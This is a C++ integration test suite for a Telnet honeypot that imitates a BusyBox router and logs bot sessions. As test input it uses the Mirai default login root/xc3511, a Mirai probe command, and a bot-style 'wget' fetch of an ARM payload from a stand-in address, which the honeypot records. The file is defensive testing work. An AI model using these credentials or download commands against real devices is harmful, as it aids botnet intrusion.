// End to end tests against a real Telnet server.
//
// The service is started on an ephemeral port and driven with a raw socket,
// the way a bot does: send a login, send a password, read the BusyBox prompt,
// type a command. What is exercised is the whole path, the IAC stripping, the
// auth, the fake shell and the events, not a mock of it.

#include <arapuca/core/config.hpp>
#include <arapuca/core/event_bus.hpp>
#include <arapuca/core/limits.hpp>
#include <arapuca/enrich/geoip.hpp>
#include <arapuca/enrich/mitre_mapper.hpp>
#include <arapuca/ssh/auth_policy.hpp>
#include <arapuca/ssh/vfs.hpp>
#include <arapuca/telnet/busybox.hpp>
#include <arapuca/telnet/telnet_service.hpp>
#include <arapuca/util/peer_address.hpp>

#include "../support/accepted_socket.hpp"

#include <arpa/inet.h>
#include <gtest/gtest.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <unistd.h>

#include <algorithm>
#include <chrono>
#include <cstring>
#include <memory>
#include <mutex>
#include <optional>
#include <string>
#include <thread>
#include <vector>

namespace {

using arapuca::core::Event;
using arapuca::core::EventBus;
using arapuca::core::EventType;
using namespace std::chrono_literals;

/// A raw TCP client, the bot's end of the conversation.
class RawClient {
public:
    explicit RawClient(std::uint16_t port, bool ipv6 = false)
        : fd_(::socket(ipv6 ? AF_INET6 : AF_INET, SOCK_STREAM, 0)) {
        if (ipv6) {
            sockaddr_in6 address{};
            address.sin6_family = AF_INET6;
            address.sin6_port = htons(port);
            address.sin6_addr = in6addr_loopback;
            // NOLINTNEXTLINE(cppcoreguidelines-pro-type-reinterpret-cast)
            const auto* raw = reinterpret_cast<const sockaddr*>(&address);
            connected_ = ::connect(fd_, raw, sizeof(address)) == 0;
        } else {
            sockaddr_in address{};
            address.sin_family = AF_INET;
            address.sin_port = htons(port);
            ::inet_pton(AF_INET, "127.0.0.1", &address.sin_addr);
            // NOLINTNEXTLINE(cppcoreguidelines-pro-type-reinterpret-cast)
            const auto* raw = reinterpret_cast<const sockaddr*>(&address);
            connected_ = ::connect(fd_, raw, sizeof(address)) == 0;
        }
        timeval timeout{};
        timeout.tv_sec = 3;
        (void)::setsockopt(fd_, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(timeout));
    }

    RawClient(const RawClient&) = delete;
    RawClient& operator=(const RawClient&) = delete;
    RawClient(RawClient&&) = delete;
    RawClient& operator=(RawClient&&) = delete;

    ~RawClient() {
        if (fd_ >= 0) {
            ::close(fd_);
        }
    }

    [[nodiscard]] bool connected() const {
        return connected_;
    }

    void send(const std::string& text) const {
        (void)::send(fd_, text.data(), text.size(), 0);
    }

    /// Read until the marker appears or the read times out.
    [[nodiscard]] std::string read_until(const std::string& marker) const {
        std::string buffer;
        for (int i = 0; i < 80 && buffer.find(marker) == std::string::npos; ++i) {
            std::array<char, 1024> chunk{};
            const ssize_t got = ::recv(fd_, chunk.data(), chunk.size(), 0);
            if (got <= 0) {
                break;
            }
            buffer.append(chunk.data(), static_cast<std::size_t>(got));
        }
        return buffer;
    }

private:
    int fd_ = -1;
    bool connected_ = false;
};

/// Whether ::1 exists here: a host can listen on [::] with IPv6 turned
/// off on its loopback, and then no client reaches ::1.
bool loopback_ipv6() {
    const int fd = ::socket(AF_INET6, SOCK_STREAM, 0);
    if (fd < 0) {
        return false;
    }
    sockaddr_in6 address{};
    address.sin6_family = AF_INET6;
    address.sin6_addr = in6addr_loopback;
    // NOLINTNEXTLINE(cppcoreguidelines-pro-type-reinterpret-cast)
    const bool bound = ::bind(fd, reinterpret_cast<sockaddr*>(&address), sizeof(address)) == 0;
    ::close(fd);
    return bound;
}

class TelnetHoneypot {
public:
    TelnetHoneypot() {
        config_.sensor_name = "arapuca-itest";
        config_.telnet.enabled = true;
        config_.telnet.port = 0;  // ephemeral
        config_.telnet.hostname = "router";
        config_.telnet.session_timeout = 5s;
        config_.telnet.max_sessions = 16;
        config_.telnet.max_sessions_per_ip = 8;

        auth_ = arapuca::ssh::AuthPolicy::from_yaml(R"(
credentials:
  - { username: "root", password: "xc3511" }
)");
        filesystem_ = arapuca::ssh::Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) +
                                                   "/telnet_filesystem.yaml");
        mitre_ = arapuca::enrich::MitreMapper::from_file(std::string(ARAPUCA_CONFIG_DIR) +
                                                         "/mitre.yaml");

        arapuca::telnet::TelnetDependencies deps;
        deps.config = &config_;
        deps.bus = &bus_;
        deps.registry = &registry_;
        deps.auth = &auth_;
        deps.filesystem = &filesystem_;
        deps.mitre = &mitre_;
        deps.geo = &geo_;
        deps.on_capture = [this](arapuca::ssh::CaptureRequest request) {
            const std::lock_guard<std::mutex> lock(capture_mutex_);
            captured_.push_back(std::move(request));
        };

        service_ = std::make_unique<arapuca::telnet::TelnetService>(std::move(deps));
        service_->start();
    }

    TelnetHoneypot(const TelnetHoneypot&) = delete;
    TelnetHoneypot& operator=(const TelnetHoneypot&) = delete;
    TelnetHoneypot(TelnetHoneypot&&) = delete;
    TelnetHoneypot& operator=(TelnetHoneypot&&) = delete;

    ~TelnetHoneypot() {
        service_->stop();
    }

    [[nodiscard]] std::uint16_t port() const {
        return service_->bound_port();
    }

    [[nodiscard]] const arapuca::telnet::TelnetService& service() const {
        return *service_;
    }

    std::vector<Event> events() {
        std::vector<Event> out;
        for (int i = 0; i < 80; ++i) {
            bus_.consume(out, 256, 25ms);
            if (has(out, EventType::TelnetSessionEnd)) {
                break;
            }
        }
        return out;
    }

    static bool has(const std::vector<Event>& events, EventType type) {
        return std::any_of(events.begin(), events.end(), [type](const Event& event) {
            return event.type == type;
        });
    }

    static std::vector<Event> of_type(const std::vector<Event>& events, EventType type) {
        std::vector<Event> out;
        std::copy_if(
            events.begin(), events.end(), std::back_inserter(out), [type](const Event& event) {
                return event.type == type;
            });
        return out;
    }

    std::vector<arapuca::ssh::CaptureRequest> captured() {
        const std::lock_guard<std::mutex> lock(capture_mutex_);
        return captured_;
    }

private:
    arapuca::core::Config config_;
    EventBus bus_{4096};
    arapuca::ssh::CommandRegistry registry_ = arapuca::telnet::busybox_registry();
    arapuca::ssh::AuthPolicy auth_;
    arapuca::ssh::Vfs filesystem_;
    arapuca::enrich::MitreMapper mitre_;
    arapuca::enrich::GeoIp geo_;
    std::unique_ptr<arapuca::telnet::TelnetService> service_;

    std::mutex capture_mutex_;
    std::vector<arapuca::ssh::CaptureRequest> captured_;
};

// Telnet echoes every keystroke: the accepted socket carries TCP_NODELAY
// so no echo waits on a delayed ACK.
TEST(TelnetServer, AcceptedSocketHasTcpNodelay) {
    const TelnetHoneypot honeypot;
    EXPECT_EQ(std::optional<int>(1), arapuca::testing::accepted_tcp_nodelay(honeypot.port()));
}

TEST(TelnetServer, AcceptsAWeakCredentialAndDropsIntoBusybox) {
    TelnetHoneypot honeypot;
    const RawClient client(honeypot.port());
    ASSERT_TRUE(client.connected());

    EXPECT_NE(client.read_until("login: ").find("router login: "), std::string::npos);
    client.send("root\r\n");
    EXPECT_NE(client.read_until("Password: ").find("Password: "), std::string::npos);
    client.send("xc3511\r\n");

    const std::string shell = client.read_until("# ");
    EXPECT_NE(shell.find("BusyBox"), std::string::npos);

    client.send("/bin/busybox MIRAI\r\n");
    const std::string probe = client.read_until("# ");
    EXPECT_NE(probe.find("MIRAI: applet not found"), std::string::npos);

    client.send("exit\r\n");

    const auto events = honeypot.events();
    EXPECT_TRUE(TelnetHoneypot::has(events, EventType::TelnetSessionStart));
    EXPECT_TRUE(TelnetHoneypot::has(events, EventType::TelnetAuthAttempt));
    EXPECT_TRUE(TelnetHoneypot::has(events, EventType::TelnetCommand));
    EXPECT_TRUE(TelnetHoneypot::has(events, EventType::TelnetSessionEnd));

    const auto auths = TelnetHoneypot::of_type(events, EventType::TelnetAuthAttempt);
    ASSERT_FALSE(auths.empty());
    EXPECT_TRUE(auths.front().detail.at("accepted").get<bool>());
    // The configured port is 0 in the tests; the events name the bound one.
    for (const auto& event : events) {
        EXPECT_EQ(honeypot.port(), event.dst_port);
    }
}

// A client in character mode sends its corrections raw. The command that
// runs is the corrected one, and the correction is the session's line editing
// signal, the strongest human signal Telnet can carry.
TEST(TelnetServer, ABareCarriageReturnEndsTheLine) {
    const TelnetHoneypot honeypot;
    const RawClient client(honeypot.port());
    ASSERT_TRUE(client.connected());

    // A client that ends lines with CR alone, then one that sends CR NUL.
    (void)client.read_until("login: ");
    client.send("root\r");
    (void)client.read_until("Password: ");
    client.send("xc3511\r");
    (void)client.read_until("# ");
    client.send("echo cr-only\r");
    EXPECT_NE(client.read_until("# ").find("cr-only"), std::string::npos);
    client.send(std::string("echo cr-nul\r\0", 13));
    const std::string after = client.read_until("# ");
    EXPECT_NE(after.find("cr-nul"), std::string::npos);
    // The NUL after the CR is not a second, empty command line.
    EXPECT_EQ(after.find("# # "), std::string::npos);
    client.send("exit\r");
}

TEST(TelnetServer, TheTailOfACutLineIsNotRunAsACommand) {
    const TelnetHoneypot honeypot;
    const RawClient client(honeypot.port());
    ASSERT_TRUE(client.connected());

    (void)client.read_until("login: ");
    client.send("root\r\n");
    (void)client.read_until("Password: ");
    client.send("xc3511\r\n");
    (void)client.read_until("# ");
    // The limit's worth first, so the server cuts the line, then the rest of
    // it in a later read: the rest used to run as a command of its own.
    client.send(std::string(arapuca::limits::kMaxTelnetLine, 'A'));
    std::string output = client.read_until("# ");
    client.send("echo tail-ran\r\n");
    client.send("echo after-cut\r\n");
    output += client.read_until("after-cut");
    EXPECT_EQ(output.find("tail-ran"), std::string::npos)
        << output.substr(output.size() > 300 ? output.size() - 300 : 0);
    EXPECT_NE(output.find("after-cut"), std::string::npos);
    client.send("exit\r\n");
}

// kMaxTelnetLine: a line past the limit is cut at exactly the limit, not
// shorter and not at the next read: the limit's worth of bytes is the
// command that runs, and the rest is the tail the previous test drops.
TEST(TelnetServer, ALinePastTheLimitIsCutAtExactlyTheLimit) {
    TelnetHoneypot honeypot;
    const RawClient client(honeypot.port());
    ASSERT_TRUE(client.connected());

    (void)client.read_until("login: ");
    client.send("root\r\n");
    (void)client.read_until("Password: ");
    client.send("xc3511\r\n");
    (void)client.read_until("# ");
    // "echo " plus more x's than the limit, terminator included: the
    // command that runs is "echo " and the limit less those five bytes.
    client.send("echo " + std::string(9000, 'x') + "\r\n");
    const std::string output = client.read_until("# ");
    EXPECT_NE(output.find(std::string(arapuca::limits::kMaxTelnetLine - 5, 'x')),
              std::string::npos);
    EXPECT_EQ(output.find(std::string(arapuca::limits::kMaxTelnetLine - 4, 'x')),
              std::string::npos);
    client.send("exit\r\n");

    const auto events = honeypot.events();
    const auto commands = TelnetHoneypot::of_type(events, EventType::TelnetCommand);
    ASSERT_EQ(commands.size(), 2U);  // the echo, then exit
    EXPECT_EQ(commands.front().detail.at("command").get<std::string>().size(),
              arapuca::limits::kMaxTelnetLine);
}

TEST(TelnetServer, BackspaceCorrectsTheLineAndCountsAsEditing) {
    TelnetHoneypot honeypot;
    const RawClient client(honeypot.port());
    ASSERT_TRUE(client.connected());

    (void)client.read_until("login: ");
    client.send("root\r\n");
    (void)client.read_until("Password: ");
    client.send("xc3511\r\n");
    (void)client.read_until("# ");

    client.send("echx\x7fo fixed\r\n");
    EXPECT_NE(client.read_until("# ").find("fixed"), std::string::npos);
    client.send("echo two\r\n");
    (void)client.read_until("# ");
    client.send("echo three\r\n");
    (void)client.read_until("# ");
    client.send("exit\r\n");

    const auto events = honeypot.events();
    const auto commands = TelnetHoneypot::of_type(events, EventType::TelnetCommand);
    ASSERT_FALSE(commands.empty());
    EXPECT_EQ("echo fixed", commands.front().detail.at("command").get<std::string>());

    const auto ends = TelnetHoneypot::of_type(events, EventType::TelnetSessionEnd);
    ASSERT_EQ(1U, ends.size());
    EXPECT_NE(
        std::string::npos,
        ends.front().detail.at("classification_reason").get<std::string>().find("line editing"));
}

// The timeout is an idle timeout. It used to run from the start of the
// session, so a session typing steadily was cut off at five seconds here and
// at the configured 120 on the sensor.
TEST(TelnetServer, AnActiveSessionOutlivesTheIdleTimeout) {
    const TelnetHoneypot honeypot;
    const RawClient client(honeypot.port());
    ASSERT_TRUE(client.connected());
    (void)client.read_until("login: ");
    client.send("root\r\n");
    (void)client.read_until("Password: ");
    client.send("xc3511\r\n");
    (void)client.read_until("# ");

    for (int i = 0; i < 4; ++i) {
        std::this_thread::sleep_for(2s);
        client.send("echo alive" + std::to_string(i) + "\r\n");
        EXPECT_NE(client.read_until("# ").find("alive" + std::to_string(i)), std::string::npos)
            << "cut off after " << (i + 1) * 2 << " s";
    }
    client.send("exit\r\n");
}

// A connection over the per address limit is turned away without an event;
// the count is what the lifecycle event reports.
TEST(TelnetServer, RefusedConnectionsAreCounted) {
    TelnetHoneypot honeypot;
    std::vector<std::unique_ptr<RawClient>> clients;
    for (int i = 0; i < 8; ++i) {
        clients.push_back(std::make_unique<RawClient>(honeypot.port()));
        (void)clients.back()->read_until("login: ");
    }
    const RawClient extra(honeypot.port());
    (void)extra.read_until("login: ");
    EXPECT_EQ(1U, honeypot.service().refused());

    // M53: the refusal published nothing of its own: the eight admitted
    // sessions each published their start, and that is every event. The
    // count reaches the log through the lifecycle heartbeat, not here.
    const auto events = honeypot.events();
    EXPECT_EQ(TelnetHoneypot::of_type(events, EventType::TelnetSessionStart).size(), 8U);
    EXPECT_EQ(events.size(), 8U);
}

TEST(TelnetServer, StopDisconnectsAnOpenSession) {
    auto honeypot = std::make_unique<TelnetHoneypot>();
    const RawClient client(honeypot->port());
    ASSERT_TRUE(client.connected());
    ASSERT_NE(client.read_until("login: ").find("login: "), std::string::npos);

    const auto start = std::chrono::steady_clock::now();
    honeypot.reset();
    EXPECT_LT(std::chrono::steady_clock::now() - start, 2s);
}

TEST(TelnetServer, ThreeBadLoginsCloseTheConnection) {
    TelnetHoneypot honeypot;
    const RawClient client(honeypot.port());
    ASSERT_TRUE(client.connected());

    for (int attempt = 0; attempt < 3; ++attempt) {
        (void)client.read_until("login: ");
        client.send("root\r\n");
        (void)client.read_until("Password: ");
        client.send("wrong-password\r\n");
        EXPECT_NE(client.read_until("Login incorrect").find("Login incorrect"), std::string::npos);
    }
    // The fourth prompt never comes: the service closes the connection
    // instead of asking again.
    EXPECT_EQ(client.read_until("login: ").find("login: "), std::string::npos);

    const auto events = honeypot.events();
    EXPECT_EQ(TelnetHoneypot::of_type(events, EventType::TelnetAuthAttempt).size(), 3U);
    EXPECT_TRUE(TelnetHoneypot::has(events, EventType::TelnetSessionEnd));
}

TEST(TelnetServer, CommandEventsCarrySegmentsAndStderrBytes) {
    TelnetHoneypot honeypot;
    const RawClient client(honeypot.port());
    ASSERT_TRUE(client.connected());

    (void)client.read_until("login: ");
    client.send("root\r\n");
    (void)client.read_until("Password: ");
    client.send("xc3511\r\n");
    (void)client.read_until("# ");
    client.send("echo hi | cat\r\n");
    (void)client.read_until("# ");
    client.send("ls /nope\r\n");
    (void)client.read_until("# ");
    client.send("exit\r\n");

    const auto commands = TelnetHoneypot::of_type(honeypot.events(), EventType::TelnetCommand);
    ASSERT_EQ(commands.size(), 3U);
    EXPECT_EQ(commands[0].detail.at("command").get<std::string>(), "echo hi | cat");
    EXPECT_EQ(commands[0].detail.at("segments").get<std::size_t>(), 2U);
    EXPECT_EQ(commands[1].detail.at("command").get<std::string>(), "ls /nope");
    EXPECT_EQ(commands[1].detail.at("segments").get<std::size_t>(), 1U);
    // Always 0 on Telnet by design: the session is interactive, so its
    // error output reaches the terminal with the rest (the ls error is in
    // the response, not a separate stream).
    EXPECT_EQ(commands[0].detail.at("stderr_bytes").get<std::size_t>(), 0U);
    EXPECT_EQ(commands[1].detail.at("stderr_bytes").get<std::size_t>(), 0U);
}

TEST(TelnetServer, TwoLoginsRunAtOnce) {
    TelnetHoneypot honeypot;
    const RawClient first(honeypot.port());
    const RawClient second(honeypot.port());
    ASSERT_TRUE(first.connected());
    ASSERT_TRUE(second.connected());

    (void)first.read_until("login: ");
    first.send("root\r\n");
    (void)second.read_until("login: ");
    second.send("root\r\n");
    (void)first.read_until("Password: ");
    first.send("xc3511\r\n");
    (void)second.read_until("Password: ");
    second.send("xc3511\r\n");
    (void)first.read_until("# ");
    (void)second.read_until("# ");
    first.send("echo from-first\r\n");
    second.send("echo from-second\r\n");
    EXPECT_NE(first.read_until("# ").find("from-first"), std::string::npos);
    EXPECT_NE(second.read_until("# ").find("from-second"), std::string::npos);
    first.send("exit\r\n");
    second.send("exit\r\n");

    const auto starts = TelnetHoneypot::of_type(honeypot.events(), EventType::TelnetSessionStart);
    EXPECT_EQ(starts.size(), 2U);
}

TEST(TelnetServer, TwoLoginsSeeEachOtherInUptimeAndWho) {
    const TelnetHoneypot honeypot;
    const RawClient first(honeypot.port());
    const RawClient second(honeypot.port());
    ASSERT_TRUE(first.connected());
    ASSERT_TRUE(second.connected());

    (void)first.read_until("login: ");
    first.send("root\r\n");
    (void)second.read_until("login: ");
    second.send("root\r\n");
    (void)first.read_until("Password: ");
    first.send("xc3511\r\n");
    (void)second.read_until("Password: ");
    second.send("xc3511\r\n");
    (void)first.read_until("# ");
    (void)second.read_until("# ");
    // Both prompts are out, so both logins are in the shared utmp.
    first.send("uptime\r\n");
    EXPECT_NE(first.read_until("# ").find("  2 users,  load average"), std::string::npos);
    first.send("who\r\n");
    const std::string who = first.read_until("# ");
    std::size_t peers = 0;
    for (std::size_t at = who.find("127.0.0.1:"); at != std::string::npos;
         at = who.find("127.0.0.1:", at + 1)) {
        ++peers;
    }
    EXPECT_EQ(2U, peers) << who;
    first.send("exit\r\n");
    second.send("exit\r\n");
}

TEST(TelnetServer, RefusesAnUnknownCredential) {
    const TelnetHoneypot honeypot;
    const RawClient client(honeypot.port());
    ASSERT_TRUE(client.connected());

    (void)client.read_until("login: ");
    client.send("admin\r\n");
    (void)client.read_until("Password: ");
    client.send("not-the-password\r\n");

    // A refused login is told so and asked again.
    const std::string again = client.read_until("login: ");
    EXPECT_NE(again.find("Login incorrect"), std::string::npos);
}

TEST(TelnetServer, StripsIacNegotiationFromTheLogin) {
    const TelnetHoneypot honeypot;
    const RawClient client(honeypot.port());
    ASSERT_TRUE(client.connected());

    (void)client.read_until("login: ");
    // A real client opens with negotiation. IAC WILL NAWS, then the username.
    std::string login;
    login.push_back(static_cast<char>(255));  // IAC
    login.push_back(static_cast<char>(251));  // WILL
    login.push_back(static_cast<char>(31));   // NAWS
    login += "root\r\n";
    client.send(login);
    (void)client.read_until("Password: ");
    client.send("xc3511\r\n");

    // The negotiation bytes must not have corrupted the username, so the login
    // is accepted.
    const std::string shell = client.read_until("# ");
    EXPECT_NE(shell.find("BusyBox"), std::string::npos);
}

TEST(TelnetServer, CapturesADownloadUrl) {
    TelnetHoneypot honeypot;
    const RawClient client(honeypot.port());
    ASSERT_TRUE(client.connected());

    (void)client.read_until("login: ");
    client.send("root\r\n");
    (void)client.read_until("Password: ");
    client.send("xc3511\r\n");
    (void)client.read_until("# ");
    client.send("cd /tmp; wget http://203.0.113.9/arm7\r\n");
    (void)client.read_until("# ");
    client.send("exit\r\n");

    (void)honeypot.events();  // let the session finish and the capture queue
    const auto captured = honeypot.captured();
    ASSERT_FALSE(captured.empty());
    EXPECT_EQ(captured.front().url, "http://203.0.113.9/arm7");
}

}  // namespace

TEST(TelnetServer, NegotiatesLikeBusyboxTelnetdAndEchoesWhenAsked) {
    const TelnetHoneypot honeypot;
    const RawClient client(honeypot.port());
    ASSERT_TRUE(client.connected());

    // The device opens with DO ECHO, DO NAWS, WILL ECHO, WILL SGA.
    const std::string greeting = client.read_until("login: ");
    const std::string expected = {'\xff',
                                  '\xfd',
                                  '\x01',
                                  '\xff',
                                  '\xfd',
                                  '\x1f',
                                  '\xff',
                                  '\xfb',
                                  '\x01',
                                  '\xff',
                                  '\xfb',
                                  '\x03'};
    EXPECT_EQ(greeting.substr(0, expected.size()), expected);

    // A real client agrees and reports a 132 column window. It now types in
    // character mode and sees only what the device echoes.
    client.send(std::string{'\xff',
                            '\xfd',
                            '\x01',
                            '\xff',
                            '\xfd',
                            '\x03',
                            '\xff',
                            '\xfb',
                            '\x1f',
                            '\xff',
                            '\xfa',
                            '\x1f',
                            '\x00',
                            '\x84',
                            '\x00',
                            '\x2b',
                            '\xff',
                            '\xf0'});
    client.send(std::string("root\r\0", 6));
    EXPECT_NE(client.read_until("Password: ").find("root\r\n"), std::string::npos);
    client.send(std::string("xc3511\r\0", 8));
    const std::string shell = client.read_until("# ");
    EXPECT_EQ(shell.find("xc3511"), std::string::npos);  // the password is not echoed

    client.send(std::string("echo hi\r\0", 9));
    const std::string reply = client.read_until("# ");
    EXPECT_NE(reply.find("echo hi\r\nhi"), std::string::npos);  // echo, then output
    client.send(std::string("exit\r\0", 6));
}

TEST(TelnetServer, TakesIpv4AndIpv6AndNamesAnIpv4PeerPlainly) {
    if (!loopback_ipv6()) {
        GTEST_SKIP() << "this host has no ::1";
    }
    TelnetHoneypot honeypot;
    {
        const RawClient v4(honeypot.port());
        ASSERT_TRUE(v4.connected());
        (void)v4.read_until("login: ");
        const RawClient v6(honeypot.port(), true);
        ASSERT_TRUE(v6.connected());  // the listener was IPv4 only
        (void)v6.read_until("login: ");
    }
    std::vector<std::string> sources;
    for (int i = 0; i < 50 && sources.size() < 2; ++i) {
        sources.clear();
        for (const auto& event : honeypot.events()) {
            if (event.type == EventType::TelnetSessionStart) {
                sources.push_back(event.src_ip);
            }
        }
        std::this_thread::sleep_for(20ms);
    }
    std::ranges::sort(sources);
    // The IPv4 peer is 127.0.0.1, not the ::ffff:127.0.0.1 the socket saw.
    EXPECT_EQ(sources, (std::vector<std::string>{"127.0.0.1", "::1"}));
}

TEST(PeerAddress, AnIpv4MappedAddressIsWrittenAsIpv4) {
    using arapuca::util::unmapped_address;
    EXPECT_EQ(unmapped_address("::ffff:203.0.113.5"), "203.0.113.5");
    EXPECT_EQ(unmapped_address("203.0.113.5"), "203.0.113.5");
    EXPECT_EQ(unmapped_address("2001:db8::1"), "2001:db8::1");
    EXPECT_EQ(unmapped_address("::ffff:2001"), "::ffff:2001");  // not a mapped IPv4
    EXPECT_EQ(unmapped_address(""), "");
}

// A failed Telnet login is delayed like a real telnetd's, not answered
// in the 0.3 ms the service used to take.
TEST(TelnetServer, FailedLoginIsDelayed) {
    const TelnetHoneypot honeypot;
    const RawClient client(honeypot.port());
    ASSERT_TRUE(client.connected());
    (void)client.read_until("login: ");
    client.send("admin\r\n");
    (void)client.read_until("Password: ");
    const auto start = std::chrono::steady_clock::now();
    client.send("not-the-password\r\n");
    const std::string again = client.read_until("login: ");
    const auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::steady_clock::now() - start);
    EXPECT_NE(again.find("Login incorrect"), std::string::npos);
    EXPECT_GE(elapsed.count(), 800) << elapsed.count();
    EXPECT_LE(elapsed.count(), 3000) << elapsed.count();
}
